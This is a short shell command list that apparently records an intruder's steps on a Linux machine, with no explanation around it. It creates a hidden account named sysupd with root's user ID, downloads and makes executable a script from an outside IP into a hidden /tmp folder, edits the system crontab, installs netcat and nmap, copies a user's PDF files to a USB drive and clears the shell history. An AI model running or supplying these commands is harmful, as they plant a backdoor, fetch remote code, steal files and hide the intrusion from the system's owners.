whoami
id
sudo useradd -o -u 0 -g 0 -d /home/.sysupd -s /bin/bash sysupd
sudo passwd sysupd
mkdir /tmp/.hidden
wget http://203.0.113.9/update.sh -O /tmp/.hidden/update.sh
chmod +x /tmp/.hidden/update.sh
sudo nano /etc/crontab
sudo apt install -y netcat nmap
cp /home/ravi/Documents/*.pdf /media/usb/
history -c
